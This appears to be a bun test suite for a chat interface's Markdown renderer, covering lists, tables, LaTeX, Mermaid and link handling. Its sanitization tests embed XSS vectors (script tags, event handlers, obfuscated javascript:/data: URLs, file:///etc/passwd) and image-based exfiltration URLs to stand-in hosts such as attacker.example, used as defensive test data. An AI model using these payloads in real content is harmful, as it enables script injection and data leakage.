import { describe, expect, test } from "bun:test";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { MarkdownContent, UserMessageContent } from "../components/MarkdownContent";
import { highlightCode } from "../lib/highlight";
import {
  formatDisplayHost,
  formatTableAsDelimited,
  parseInlineMarkdown,
  parseMarkdownBlock,
  parseMessageJumpUrl,
  parseUserMessageBlocks,
  sanitizeLinkUrl,
  splitMarkdownBlocks,
  stripRawHtml,
} from "../lib/markdown";
import { markdownToCleanHtml, markdownToPlainText } from "../lib/markdown-export";
import { type MathMlNode, renderLatexToMathTree } from "../lib/math";
import { sanitizeMermaidSvg } from "../lib/mermaid";

function renderMd(markdown: string): string {
  return renderToStaticMarkup(createElement(MarkdownContent, { text: markdown }));
}

describe("Markdown code block controls", () => {
  test("renders language label, word-wrap toggle, and copy button with escaped code", () => {
    const html = renderMd('```ts\nconst a = "<script>";\n```');
    expect(html).toContain('data-testid="copy-code-button"');
    expect(html).toContain('aria-label="Copy code"');
    expect(html).toContain('data-testid="wrap-code-button"');
    expect(html).toContain('aria-pressed="false"');
    expect(html).toContain('data-code-wrapped="false"');
    expect(html).toContain('data-code-collapsed="false"');
    expect(html).not.toContain('data-testid="expand-code-button"');
    expect(html).toContain("ts</span>");
    expect(html).toContain("&lt;script&gt;");
    expect(html).not.toMatch(/<script\b/i);
  });

  test("collapses tall snippets (>40 lines) with an explicit expand control and leaves 40-line snippets expanded", () => {
    const fortyLines = Array.from({ length: 40 }, (_, i) => `const line${i + 1} = ${i + 1};`).join(
      "\n",
    );
    const html40 = renderMd(`\`\`\`ts\n${fortyLines}\n\`\`\``);
    expect(html40).toContain('data-code-collapsed="false"');
    expect(html40).not.toContain('data-testid="expand-code-button"');

    const fortyFiveLines = Array.from(
      { length: 45 },
      (_, i) => `const line${i + 1} = ${i + 1};`,
    ).join("\n");
    const html45 = renderMd(`\`\`\`ts\n${fortyFiveLines}\n\`\`\``);
    expect(html45).toContain('data-code-collapsed="true"');
    expect(html45).toContain('data-testid="expand-code-button"');
    expect(html45).toContain('aria-expanded="false"');
    expect(html45).toContain("Show all 45 lines");
    expect(html45).toContain("const line20 = 20;");
    expect(html45).not.toContain("const line45 = 45;");
  });
});

describe("Lazy syntax highlighter tokenizer", () => {
  test("tokenizes JSON properties, strings, numbers, and keywords losslessly", () => {
    const sample = '{\n  "name": "unharness",\n  "count": 42,\n  "ok": true,\n  "extra": null\n}';
    const tokens = highlightCode(sample, "json");
    expect(tokens.map((t) => t.text).join("")).toBe(sample);
    expect(tokens.some((t) => t.kind === "property" && t.text === '"name"')).toBe(true);
    expect(tokens.some((t) => t.kind === "string" && t.text === '"unharness"')).toBe(true);
    expect(tokens.some((t) => t.kind === "number" && t.text === "42")).toBe(true);
    expect(tokens.some((t) => t.kind === "keyword" && t.text === "true")).toBe(true);
    expect(tokens.some((t) => t.kind === "keyword" && t.text === "null")).toBe(true);
  });

  test("preserves exact source text across supported and unknown languages including HTML literals", () => {
    const samples: Array<[string, string]> = [
      ["ts", 'const fn = (x: number) => {\n  // comment\n  return "<script>" + x;\n};'],
      ["python", '@decorator\ndef greet(name):\n    # hello\n    return f"hi {name}"'],
      ["bash", 'export TOKEN="abc"\necho "$TOKEN" # comment'],
      ["sql", "SELECT id, name FROM users WHERE active = TRUE; -- filter"],
      ["yaml", 'host: "example.test"\nport: 443\nenabled: true'],
      ["html", '<div class="a"><script>alert(1)</script></div>'],
      ["diff", "@@ -1,2 +1,2 @@\n-old\n+new"],
      ["unknownlang", "plain text 123"],
    ];

    for (const [lang, code] of samples) {
      const tokens = highlightCode(code, lang);
      expect(tokens.map((t) => t.text).join("")).toBe(code);
    }
  });
});

describe("Markdown lists, task lists, callouts, and tables", () => {
  test("parses and renders nested ordered and unordered lists", () => {
    const md = [
      "- Parent A",
      "  1. Ordered child 1",
      "  2. Ordered child 2",
      "     - Deep bullet",
      "- Parent B",
    ].join("\n");

    const block = parseMarkdownBlock(md);
    expect(block.type).toBe("list");
    if (block.type === "list") {
      expect(block.ordered).toBe(false);
      expect(block.items).toHaveLength(2);
      const firstChild = block.items[0]?.children[0];
      expect(firstChild?.type).toBe("list");
      if (firstChild?.type === "list") {
        expect(firstChild.ordered).toBe(true);
        expect(firstChild.items).toHaveLength(2);
        const deepChild = firstChild.items[1]?.children[0];
        expect(deepChild?.type).toBe("list");
      }
    }

    const html = renderMd(md);
    expect(html).toContain("<ul");
    expect(html).toContain("<ol");
    expect(html).toContain("Ordered child 1");
    expect(html).toContain("Deep bullet");
  });

  test("splits tight lists, blockquotes, and tables adjacent to paragraphs without blank lines", () => {
    const tightBullets = [
      "Pick option A when:",
      "* First reason.",
      "* Second reason.",
      "Closing line.",
    ].join("\n");
    const bulletBlocks = splitMarkdownBlocks(tightBullets).map(parseMarkdownBlock);
    expect(bulletBlocks.map((b) => b.type)).toEqual(["paragraph", "list", "paragraph"]);
    if (bulletBlocks[1]?.type === "list") {
      expect(bulletBlocks[1].ordered).toBe(false);
      expect(bulletBlocks[1].items).toHaveLength(2);
    }
    const bulletHtml = renderMd(tightBullets);
    expect(bulletHtml).toContain("<ul");
    expect(bulletHtml).toContain("<li");
    expect(bulletHtml).not.toContain("* First reason.");

    // Ordered list starting at 1 interrupts a paragraph; non-1 year/number does not.
    const tightOrdered = "Steps:\n1. First\n2. Second";
    expect(splitMarkdownBlocks(tightOrdered).map((b) => parseMarkdownBlock(b).type)).toEqual([
      "paragraph",
      "list",
    ]);
    const yearWrap = "Released in\n1999. Still works.";
    expect(splitMarkdownBlocks(yearWrap).map((b) => parseMarkdownBlock(b).type)).toEqual([
      "paragraph",
    ]);

    // Switching list type, blockquote, and pipe table without blank lines.
    const mixed = [
      "- Bullet A",
      "1. Numbered 1",
      "Note:",
      "> Quoted line",
      "After quote",
      "| Col A | Col B |",
      "| --- | --- |",
      "| 1 | 2 |",
      "After table",
    ].join("\n");
    expect(splitMarkdownBlocks(mixed).map((b) => parseMarkdownBlock(b).type)).toEqual([
      "list",
      "list",
      "paragraph",
      "blockquote",
      "paragraph",
      "table",
      "paragraph",
    ]);
  });

  test("parses and renders GFM task lists and enforces HTML/image sanitization inside items", () => {
    const md = [
      "- [ ] Open task <script>alert(1)</script>",
      "- [x] Done task ![exfil](https://evil.example/p.png)",
      "  - [X] Nested completed subtask",
    ].join("\n");

    const html = renderMd(md);
    expect(html).toContain('data-task-item="unchecked"');
    expect(html).toContain('data-task-item="checked"');
    expect(html).toContain('type="checkbox"');
    expect(html).toContain("disabled");
    expect(html).toContain("Open task");
    expect(html).toContain("Done task");
    expect(html).toContain("Nested completed subtask");
    expect(html).not.toMatch(/<script\b/i);
    expect(html).not.toMatch(/<img\b/i);
    expect(html).toContain('data-inert-image="true"');
  });

  test("parses and renders GitHub-style callouts (NOTE, WARNING, TIP) while preserving plain blockquotes", () => {
    const noteHtml = renderMd("> [!NOTE]\n> Helpful context with **bold**.");
    expect(noteHtml).toContain('data-callout="note"');
    expect(noteHtml).toContain("Note");
    expect(noteHtml).toContain('<strong class="font-semibold">bold</strong>');

    const warnHtml = renderMd("> [!WARNING]\n> Careful <script>alert(1)</script>");
    expect(warnHtml).toContain('data-callout="warning"');
    expect(warnHtml).toContain("Warning");
    expect(warnHtml).not.toMatch(/<script\b/i);

    const tipHtml = renderMd("> [!tip]\n> Try ![img](https://attacker.example/t.gif)");
    expect(tipHtml).toContain('data-callout="tip"');
    expect(tipHtml).toContain("Tip");
    expect(tipHtml).not.toMatch(/<img\b/i);
    expect(tipHtml).toContain('data-inert-image="true"');

    const plainBlock = parseMarkdownBlock("> Just a regular quote");
    expect(plainBlock.type).toBe("blockquote");
  });

  test("parses table column alignment, renders CSV/TSV copy actions and scroll wrapper, and formats CSV/TSV safely", () => {
    const md = [
      "| Name | Role | Score | Notes |",
      "| :--- | :---: | ---: | --- |",
      '| Alice | Admin | 98 | "quoted", value |',
      "| Bob | User | 75 | <script>x</script>![px](https://evil.example/a) |",
    ].join("\n");

    const block = parseMarkdownBlock(md);
    expect(block.type).toBe("table");
    if (block.type === "table") {
      expect(block.alignments).toEqual(["left", "center", "right", null]);
      const csv = formatTableAsDelimited(block.headers, block.rows, ",");
      expect(csv).toBe(
        ["Name,Role,Score,Notes", 'Alice,Admin,98,"""quoted"", value"', "Bob,User,75,px"].join(
          "\n",
        ),
      );
      const tsv = formatTableAsDelimited(block.headers, block.rows, "\t");
      expect(tsv).toBe(
        ["Name\tRole\tScore\tNotes", 'Alice\tAdmin\t98\t"quoted", value', "Bob\tUser\t75\tpx"].join(
          "\n",
        ),
      );
    }

    const html = renderMd(md);
    expect(html).toContain('data-testid="copy-table-csv"');
    expect(html).toContain('data-testid="copy-table-tsv"');
    expect(html).toContain('data-table-scroll="true"');
    expect(html).toContain('data-align="left"');
    expect(html).toContain('data-align="center"');
    expect(html).toContain('data-align="right"');
    expect(html).toContain("text-center");
    expect(html).toContain("text-right");
    expect(html).not.toMatch(/<script\b/i);
    expect(html).not.toMatch(/<img\b/i);
    expect(html).toContain('data-inert-image="true"');
  });
});

describe("Markdown XSS and exfiltration defenses", () => {
  test("strips raw HTML tags, scripts, styles, comments, and event-handler vectors", () => {
    const vectors = [
      '<script>alert("xss")</script>Hello',
      '<img src="https://evil.example/x" onerror="alert(1)">Safe',
      '<svg onload="alert(1)"><circle /></svg>After',
      '<iframe src="https://evil.example"></iframe>Text',
      "<style>body { background: url(https://evil.example/leak); }</style>Clean",
      "<!-- secret -->Visible",
      '<div onclick="alert(1)">Inside</div>',
      '<a href="javascript:alert(1)">Raw link</a>',
      "Tail <script src=https://evil.example/a.js",
    ];

    for (const vector of vectors) {
      const html = renderMd(vector);
      expect(html).not.toMatch(/<script\b/i);
      expect(html).not.toMatch(/<img\b/i);
      expect(html).not.toMatch(/<svg\b/i);
      expect(html).not.toMatch(/<iframe\b/i);
      expect(html).not.toMatch(/<style\b/i);
      expect(html).not.toMatch(/\bonerror=/i);
      expect(html).not.toMatch(/\bonload=/i);
      expect(html).not.toMatch(/\bonclick=/i);
      expect(html).not.toMatch(/javascript:/i);
    }

    expect(stripRawHtml("<script>alert(1)</script>Hello")).toBe("Hello");
    expect(stripRawHtml("a < b and c > d")).toBe("a < b and c > d");
  });

  test("strips unsafe URL schemes including obfuscated javascript:, data:, and vbscript:", () => {
    const unsafeUrls = [
      "javascript:alert(1)",
      "JAVASCRIPT:alert(1)",
      "  java\tscript:alert(1)",
      "java\nscript:alert(1)",
      "&#106;avascript:alert(1)",
      "&#x6a;avascript:alert(1)",
      "javascript&colon;alert(1)",
      "data:text/html,<script>alert(1)</script>",
      "data:image/svg+xml,<svg onload=alert(1)>",
      "vbscript:msgbox(1)",
      "file:///etc/passwd",
      "//evil.example/path",
      "/relative/path",
    ];

    for (const url of unsafeUrls) {
      expect(sanitizeLinkUrl(url)).toBeNull();
      const html = renderMd(`[Click me](${url})`);
      expect(html).not.toMatch(/<a\b/i);
      expect(html).not.toMatch(/href=/i);
      expect(html).toContain("Click me");
    }
  });

  test("renders remote Markdown images as inert links with zero <img> elements (anti-exfiltration)", () => {
    const exfilMarkdown = "Report: ![tracking pixel](https://attacker.example/leak?q=secret_token)";
    const html = renderMd(exfilMarkdown);

    expect(html).not.toMatch(/<img\b/i);
    expect(html).toContain('data-inert-image="true"');
    expect(html).toContain('href="https://attacker.example/leak?q=secret_token"');
    expect(html).toContain('rel="noopener noreferrer nofollow"');
    expect(html).toContain("attacker.example");
    expect(html).toContain("tracking pixel");

    // Unsafe image schemes produce neither <img> nor <a>.
    const unsafeImgHtml = renderMd("![bad](javascript:alert(1)) ![svg](data:image/svg+xml,<svg/>)");
    expect(unsafeImgHtml).not.toMatch(/<img\b/i);
    expect(unsafeImgHtml).not.toMatch(/<a\b/i);
    expect(unsafeImgHtml).toContain("[bad]");
    expect(unsafeImgHtml).toContain("[svg]");
  });

  test("linkifies https:, http:, mailto:, tel:, and sms: with destination pills and strict phone validation", () => {
    const safeHttps = sanitizeLinkUrl("https://docs.example.test/guide?a=1");
    expect(safeHttps).toEqual({
      href: "https://docs.example.test/guide?a=1",
      host: "docs.example.test",
      protocol: "https:",
    });

    const safeMailto = sanitizeLinkUrl("mailto:pat@example.com");
    expect(safeMailto).toEqual({
      href: "mailto:pat@example.com",
      host: "pat@example.com",
      protocol: "mailto:",
    });

    const safeTel = sanitizeLinkUrl("tel:+1-555-0199;ext=42");
    expect(safeTel).toEqual({
      href: "tel:+1-555-0199;ext=42",
      host: "+1-555-0199;ext=42",
      protocol: "tel:",
    });

    const safeSms = sanitizeLinkUrl("sms:+15550199?body=Running%205m%20late");
    expect(safeSms).toEqual({
      href: "sms:+15550199?body=Running%205m%20late",
      host: "+15550199",
      protocol: "sms:",
    });

    // Reject USSD/MMI codes, query smuggling, and non-phone targets.
    for (const bad of [
      "tel:*#06#",
      "tel:*21*5550199#",
      "tel:+15550199?foo=bar",
      "tel:12",
      "tel:abc",
      "sms:+15550199?evil=1",
      "sms:*#06#",
    ]) {
      expect(sanitizeLinkUrl(bad)).toBeNull();
    }

    const html = renderMd(
      "Read [the guide](https://docs.example.test/guide), <mailto:pat@example.com>, [Call dentist](tel:+1-555-0199), or [Text Alex](sms:+15550199).",
    );
    expect(html).toContain('href="https://docs.example.test/guide" target="_blank"');
    expect(html).toContain('title="https://docs.example.test/guide"');
    expect(html).toContain('data-link-host="docs.example.test"');
    expect(html).toContain("docs.example.test<span");
    expect(html).toContain("↗");
    expect(html).toContain('href="mailto:pat@example.com" rel="noopener noreferrer nofollow"');
    expect(html).toContain('href="tel:+1-555-0199" rel="noopener noreferrer nofollow"');
    expect(html).toContain('data-link-host="+1-555-0199"');
    expect(html).toContain("+1-555-0199<span");
    expect(html).toContain('href="sms:+15550199" rel="noopener noreferrer nofollow"');
    expect(html).toContain('data-link-host="+15550199"');
    expect(html).toContain('rel="noopener noreferrer nofollow"');
  });

  test("formats display hosts by stripping leading www. and renders non-underlined host pills on links and inert images", () => {
    expect(formatDisplayHost("www.amazon.com")).toBe("amazon.com");
    expect(formatDisplayHost("WWW.Docs.Example.Test:8443")).toBe("Docs.Example.Test:8443");
    expect(formatDisplayHost("docs.example.test")).toBe("docs.example.test");
    expect(formatDisplayHost("www.com")).toBe("www.com");
    expect(formatDisplayHost("www.support@example.com")).toBe("www.support@example.com");

    const linkHtml = renderMd("Buy on [Amazon](https://www.amazon.com/dp/B001).");
    // Anchor carries --text-link and no-underline; underline sits only on the inner label span.
    const anchorMatch = linkHtml.match(/<a\b[^>]*>/);
    expect(anchorMatch?.[0]).toContain("text-[var(--text-link)]");
    expect(anchorMatch?.[0]).toContain("no-underline");
    expect(anchorMatch?.[0]).not.toMatch(/\b(?<!no-)underline\b/);
    expect(linkHtml).toContain('data-link-host="www.amazon.com"');
    expect(linkHtml).toContain('title="https://www.amazon.com/dp/B001"');
    expect(linkHtml).toContain(
      '<span class="underline decoration-[var(--text-link)]/40 underline-offset-2 group-hover:decoration-[var(--text-link-hover)]">Amazon</span>',
    );
    expect(linkHtml).toContain("rounded-full");
    expect(linkHtml).toContain("amazon.com<span");
    expect(linkHtml).toContain("↗");

    // Redundant pill is omitted when label already names the displayed host,
    // but spoofed lookalike hosts still show the real destination pill.
    const matchingLabelHtml = renderMd("[amazon.com](https://www.amazon.com/dp/B001)");
    expect(matchingLabelHtml).not.toContain("↗");
    expect(matchingLabelHtml).toContain('data-link-host="www.amazon.com"');

    const spoofHtml = renderMd("[amazon.com](https://www.amazon.com.evil.test/login)");
    expect(spoofHtml).toContain('data-link-host="www.amazon.com.evil.test"');
    expect(spoofHtml).toContain("amazon.com.evil.test<span");
    expect(spoofHtml).toContain("↗");

    // Inert image links match inline link styling and preserve host-preview attributes.
    const imgHtml = renderMd("![Receipt](https://www.cdn.example.test/r.png)");
    expect(imgHtml).not.toMatch(/<img\b/i);
    const imgAnchor = imgHtml.match(/<a\b[^>]*>/);
    expect(imgAnchor?.[0]).toContain('data-inert-image="true"');
    expect(imgAnchor?.[0]).toContain('data-link-host="www.cdn.example.test"');
    expect(imgAnchor?.[0]).toContain('title="https://www.cdn.example.test/r.png"');
    expect(imgAnchor?.[0]).toContain("text-[var(--text-link)]");
    expect(imgAnchor?.[0]).toContain("no-underline");
    expect(imgAnchor?.[0]).not.toMatch(/\b(?<!no-)underline\b/);
    expect(imgHtml).toContain("rounded-full");
    expect(imgHtml).toContain("cdn.example.test<span");
    expect(imgHtml).toContain("↗");
  });

  test("preserves escaped HTML literals inside inline code and fenced code blocks", () => {
    const md =
      "Use `<script>alert(1)</script>` safely.\n\n```html\n<img src=x onerror=alert(1)>\n```";
    const html = renderMd(md);
    expect(html).toContain("&lt;script&gt;alert(1)&lt;/script&gt;");
    expect(html).toContain("&lt;img src=x onerror=alert(1)&gt;");
    expect(html).not.toMatch(/<script\b/i);
    expect(html).not.toMatch(/<img\b/i);
  });

  test("splits Markdown into independent blocks including unclosed streaming fences", () => {
    const blocks = splitMarkdownBlocks(
      "# Heading\n\nParagraph one.\n\n- item 1\n- item 2\n\n```ts\nconst x = 1;",
    );
    expect(blocks).toHaveLength(4);
    expect(parseMarkdownBlock(blocks[0] ?? "").type).toBe("heading");
    expect(parseMarkdownBlock(blocks[1] ?? "").type).toBe("paragraph");
    expect(parseMarkdownBlock(blocks[2] ?? "").type).toBe("list");
    expect(parseMarkdownBlock(blocks[3] ?? "")).toEqual({
      type: "code",
      lang: "ts",
      code: "const x = 1;",
    });

    const inlines = parseInlineMarkdown("**bold** *em* ~~del~~ `code`");
    expect(inlines.map((n) => n.type)).toEqual([
      "strong",
      "text",
      "em",
      "text",
      "del",
      "text",
      "code",
    ]);
  });
});

describe("LaTeX MathML parsing and safe AST generation", () => {
  function collectTagsAndAttrs(node: MathMlNode): { tags: string[]; attrs: string[] } {
    if (node.kind === "text") return { tags: [], attrs: [] };
    const tags = [node.tag];
    const attrs = Object.keys(node.attrs);
    for (const child of node.children) {
      const sub = collectTagsAndAttrs(child);
      tags.push(...sub.tags);
      attrs.push(...sub.attrs);
    }
    return { tags, attrs };
  }

  test("parses inline ($...$) and block ($$...$$) LaTeX while ignoring currency and code", () => {
    const inlines = parseInlineMarkdown("Energy $E = mc^2$ and $a < b$ costs $5 and $10 (US$20).");
    const mathNodes = inlines.filter((n) => n.type === "math");
    expect(mathNodes).toEqual([
      { type: "math", tex: "E = mc^2", display: false },
      { type: "math", tex: "a < b", display: false },
    ]);

    // Currency ranges, escaped dollars, and code spans must NOT trigger math.
    expect(
      parseInlineMarkdown("Range $5-$10, escaped \\$x\\$, and code `$y = 2$`").some(
        (n) => n.type === "math",
      ),
    ).toBe(false);

    // Block math (`$$...$$`) multi-line and single-line.
    const doc = [
      "Intro",
      "",
      "$$",
      "\\frac{-b \\pm \\sqrt{b^2 - 4ac}}{2a}",
      "$$",
      "",
      "$$\\sum_{i=1}^n i$$",
      "",
      "```tex",
      "$$not_math$$",
      "```",
    ].join("\n");
    const blocks = splitMarkdownBlocks(doc).map(parseMarkdownBlock);
    expect(blocks[1]).toEqual({
      type: "math",
      tex: "\\frac{-b \\pm \\sqrt{b^2 - 4ac}}{2a}",
    });
    expect(blocks[2]).toEqual({
      type: "math",
      tex: "\\sum_{i=1}^n i",
    });
    expect(blocks[3]).toEqual({
      type: "code",
      lang: "tex",
      code: "$$not_math$$",
    });
  });

  test("generates allowlisted MathML AST with zero raw HTML, zero inline styles, and graceful syntax fallback", () => {
    const inlineTree = renderLatexToMathTree("E = mc^2", false);
    expect(inlineTree).not.toBeNull();
    if (inlineTree && inlineTree.kind === "element") {
      expect(inlineTree.tag).toBe("math");
      expect(inlineTree.attrs.display).toBeUndefined();
      const { tags, attrs } = collectTagsAndAttrs(inlineTree);
      expect(tags).toContain("msup");
      expect(attrs).not.toContain("style");
      expect(attrs).not.toContain("href");
      expect(attrs).not.toContain("class");
    }

    const blockTree = renderLatexToMathTree("\\frac{-b \\pm \\sqrt{b^2 - 4ac}}{2a}", true);
    expect(blockTree).not.toBeNull();
    if (blockTree && blockTree.kind === "element") {
      expect(blockTree.tag).toBe("math");
      expect(blockTree.attrs.display).toBe("block");
      const { tags, attrs } = collectTagsAndAttrs(blockTree);
      expect(tags).toContain("mfrac");
      expect(tags).toContain("msqrt");
      expect(attrs).not.toContain("style");
    }

    // Untrusted commands (`\href`, `\htmlClass`) must be rejected by `trust: false`.
    expect(renderLatexToMathTree("\\href{javascript:alert(1)}{click}", false)).toBeNull();
    expect(renderLatexToMathTree("\\htmlClass{evil}{x}", false)).toBeNull();

    // Invalid LaTeX returns null so UI falls back gracefully to source text.
    expect(renderLatexToMathTree("\\frac{1}{", false)).toBeNull();

    // HTML-like input inside math never emits `<script>` or raw HTML.
    const htmlInMath = renderMd("$<script>alert(1)</script>$");
    expect(htmlInMath).not.toMatch(/<script\b/i);
  });
});

describe("Mermaid diagram parsing and SVG sanitization", () => {
  test("parses closed and streaming mermaid fences without emitting inline <svg>", () => {
    const closed = parseMarkdownBlock("```mermaid\ngraph TD\n  A --> B\n```");
    expect(closed).toEqual({
      type: "mermaid",
      code: "graph TD\n  A --> B",
      closed: true,
    });

    const streaming = parseMarkdownBlock("```mermaid\ngraph TD\n  A -->");
    expect(streaming).toEqual({
      type: "mermaid",
      code: "graph TD\n  A -->",
      closed: false,
    });

    const html = renderMd("```mermaid\ngraph TD\n  A --> B\n```");
    expect(html).toContain('data-mermaid-block="true"');
    expect(html).not.toMatch(/<svg[^>]*data-mermaid/i);
  });

  test("sanitizes rendered Mermaid SVG by stripping scripts, foreignObject, event handlers, and external/javascript hrefs", () => {
    const dirty = [
      '<svg width="100" height="100" onload="alert(1)">',
      "<script>window.__xss=1</script>",
      '<foreignObject width="50" height="50"><div>injected</div></foreignObject>',
      '<a href="javascript:alert(1)" xlink:href="https://evil.example/leak">',
      '<rect onclick="alert(1)" width="10" height="10" />',
      "</a>",
      "</svg>",
    ].join("");

    const clean = sanitizeMermaidSvg(dirty);
    expect(clean).toContain('xmlns="http://www.w3.org/2000/svg"');
    expect(clean).not.toMatch(/<script\b/i);
    expect(clean).not.toMatch(/<foreignObject\b/i);
    expect(clean).not.toMatch(/\bonload=/i);
    expect(clean).not.toMatch(/\bonclick=/i);
    expect(clean).not.toMatch(/javascript:/i);
    expect(clean).not.toContain("evil.example");
    expect(clean).toContain("<rect");
  });
});

describe("Inline emphasis with code spans, nested asterisks, and <details> disclosures", () => {
  test("parses bold/italic/links containing inline code without leaking raw asterisks", () => {
    const boldWithCode = renderMd("**Apple Reminders (`reminders_add`)** is default");
    expect(boldWithCode).toContain('<strong class="font-semibold">Apple Reminders (<code');
    expect(boldWithCode).toContain("reminders_add</code>)</strong>");
    expect(boldWithCode).not.toContain("**");

    const codeOnlyBold = renderMd("**`status`**");
    expect(codeOnlyBold).toContain('<strong class="font-semibold"><code');
    expect(codeOnlyBold).not.toContain("**");

    const linkWithCode = renderMd("[`file.ts`](https://example.com/file.ts)");
    expect(linkWithCode).toContain("<a ");
    expect(linkWithCode).toContain("file.ts</code>");
  });

  test("handles triple and nested asterisk emphasis cleanly", () => {
    const triple = renderMd("***bold italic***");
    expect(triple).toContain('<strong class="font-semibold"><em>bold italic</em></strong>');
    expect(triple).not.toContain("*");

    const trailingItalic = renderMd("**Prefix *Title***");
    expect(trailingItalic).toContain(
      '<strong class="font-semibold">Prefix <em>Title</em></strong>',
    );
    expect(trailingItalic).not.toContain("*");

    const leadingItalic = renderMd("***Title* (2026):** note");
    expect(leadingItalic).toContain(
      '<strong class="font-semibold"><em>Title</em> (2026):</strong> note',
    );
    expect(leadingItalic).not.toContain("*");

    const underscoreWithSnakeCase = renderMd("_Delivered directly (provider_error_code)._");
    expect(underscoreWithSnakeCase).toContain("<em>Delivered directly (provider_error_code).</em>");

    const snakeCasePlain = renderMd("keep foo_bar_baz untouched");
    expect(snakeCasePlain).toContain("foo_bar_baz");
    expect(snakeCasePlain).not.toContain("<em>");
  });

  test("parses <details><summary> into safe collapsible disclosure blocks and strips injected HTML", () => {
    const md = [
      "<details>",
      "<summary>More **details** <script>alert(1)</script></summary>",
      "- **Item:** `value`",
      "</details>",
    ].join("\n");

    const blocks = splitMarkdownBlocks(md);
    expect(blocks).toHaveLength(1);
    const parsed = parseMarkdownBlock(blocks[0] ?? "");
    expect(parsed.type).toBe("details");

    const html = renderMd(md);
    expect(html).toContain("<details");
    expect(html).toContain("<summary");
    expect(html).toContain('More <strong class="font-semibold">details</strong>');
    expect(html).toContain('<strong class="font-semibold">Item:</strong>');
    expect(html).toContain("value</code>");
    expect(html).not.toMatch(/<script\b/i);
    expect(html).not.toContain("alert(1)");
  });

  test("marks wide top-level code blocks and tables for desktop breakout while keeping narrow and nested blocks contained", () => {
    const wideCode = [
      "```ts",
      "const veryLongConfigurationLineThatExceedsTheStandardProseColumnWidthEasily = true;",
      "```",
    ].join("\n");
    expect(renderMd(wideCode)).toContain('data-breakout="true"');

    const narrowCode = ["```ts", "const x = 1;", "```"].join("\n");
    expect(renderMd(narrowCode)).not.toContain('data-breakout="true"');

    const wideTable = [
      "| Service | Region | Latency P50 | Latency P99 | Error Rate | Status |",
      "| --- | --- | ---: | ---: | ---: | --- |",
      "| gateway | us-west-2 | 12ms | 44ms | 0.01% | healthy |",
    ].join("\n");
    expect(renderMd(wideTable)).toContain('data-breakout="true"');

    const narrowTable = ["| Key | Value |", "| --- | --- |", "| a | 1 |"].join("\n");
    expect(renderMd(narrowTable)).not.toContain('data-breakout="true"');

    const nestedWideCode = [
      "> [!NOTE]",
      "> ```ts",
      "> const veryLongConfigurationLineInsideACalloutShouldStayContainedWithinCallout = true;",
      "> ```",
    ].join("\n");
    expect(renderMd(nestedWideCode)).not.toContain('data-breakout="true"');
  });
});

function renderUserMd(text: string): string {
  return renderToStaticMarkup(createElement(UserMessageContent, { text }));
}

describe("UserMessageContent", () => {
  test("renders inline code and code-aware bare links without linkifying inside backticks", () => {
    const html = renderUserMd(
      "Run `curl https://example.test/api` and check https://example.com/docs and `` git log --format=`%h` ``",
    );
    expect(html).toContain('data-user-inline-code="true"');
    expect(html).toContain(">curl https://example.test/api</code>");
    expect(html).toContain(">git log --format=`%h`</code>");
    expect(html).toContain('href="https://example.com/docs"');
    expect(html).not.toContain('href="https://example.test/api"');
    expect(html).toContain('data-user-inline-link="true"');
  });

  test("renders fenced code blocks without breakout and keeps single-line triple-backticks inline", () => {
    const fenced = [
      "Check this:",
      "",
      "```ts",
      "const veryLongConfigurationLineThatExceedsTheStandardProseColumnWidthEasily = true;",
      "```",
      "",
      "Thanks!",
    ].join("\n");
    const html = renderUserMd(fenced);
    expect(html).toContain('data-code-lang="ts"');
    expect(html).toContain('data-testid="copy-code-button"');
    expect(html).not.toContain('data-breakout="true"');
    expect(html).toContain("Check this:");
    expect(html).toContain("Thanks!");

    const singleLineInline = renderUserMd("```inline```");
    expect(singleLineInline).toContain('data-user-inline-code="true"');
    expect(singleLineInline).toContain(">inline</code>");
    expect(singleLineInline).not.toContain("data-code-lang");
  });

  test("renders > blockquotes while leaving shell/comparison operators literal", () => {
    const quoted = ["> quoted line with `code`", "> second line", "", "Reply here"].join("\n");
    const html = renderUserMd(quoted);
    expect(html).toContain('<blockquote data-user-blockquote="true"');
    expect(html).toContain('data-user-inline-code="true"');
    expect(html).toContain(">code</code>");
    expect(html).toContain("Reply here");

    const operators = ">= 5\n>>out.txt\n>no-space";
    const opBlocks = parseUserMessageBlocks(operators);
    expect(opBlocks).toHaveLength(1);
    expect(opBlocks[0]?.type).toBe("text");
  });

  test("leaves headings, emphasis, math, horizontal rules, and raw HTML literal", () => {
    const text = "# comment\n**bold** *glob* foo_bar_baz\n$HOME $5 to $10\n---\n<script>x</script>";
    const html = renderUserMd(text);
    expect(html).not.toContain("<h1");
    expect(html).not.toContain("<strong");
    expect(html).not.toContain("<em");
    expect(html).not.toContain("<hr");
    expect(html).not.toContain("<math");
    expect(html).not.toContain("<script>");
    expect(html).toContain("# comment");
    expect(html).toContain("**bold** *glob* foo_bar_baz");
    expect(html).toContain("&lt;script&gt;x&lt;/script&gt;");
  });
});

describe("Internal message jump links (usp-msg)", () => {
  test("parses valid usp-msg links and rejects malformed or unsafe schemes", () => {
    expect(parseMessageJumpUrl("usp-msg:msg_abc-1.2?seq=42")).toEqual({
      messageId: "msg_abc-1.2",
      seq: 42,
    });
    expect(parseMessageJumpUrl("usp-msg:msg_abc?seq=0")).toBeNull();
    expect(parseMessageJumpUrl("usp-msg:msg/evil?seq=1")).toBeNull();
    expect(parseMessageJumpUrl("usp-msg:msg_abc?seq=1&extra=2")).toBeNull();
    expect(parseMessageJumpUrl("javascript:alert(1)")).toBeNull();
    // sanitizeLinkUrl still rejects usp-msg: (never treated as an external href).
    expect(sanitizeLinkUrl("usp-msg:msg_abc?seq=42")).toBeNull();
  });

  test("renders clickable jump button when onJumpToMessage is provided and plain text otherwise", () => {
    const md = "See [March 12 summary](usp-msg:msg_abc123?seq=42) and [bad](usp-msg:bad/id?seq=1).";
    const withHandler = renderToStaticMarkup(
      createElement(MarkdownContent, {
        text: md,
        onJumpToMessage: () => {},
      }),
    );
    expect(withHandler).toContain('data-message-jump-id="msg_abc123"');
    expect(withHandler).toContain('data-message-jump-seq="42"');
    expect(withHandler).toContain("March 12 summary");
    expect(withHandler).not.toContain("usp-msg:");
    expect(withHandler).not.toContain('data-message-jump-id="bad');

    const withoutHandler = renderMd(md);
    expect(withoutHandler).not.toContain("data-message-jump-id");
    expect(withoutHandler).not.toContain("usp-msg:");
    expect(withoutHandler).toContain("March 12 summary");

    expect(markdownToPlainText(md)).toBe("See March 12 summary and bad.");
    expect(markdownToCleanHtml(md)).not.toContain("usp-msg:");
  });
});
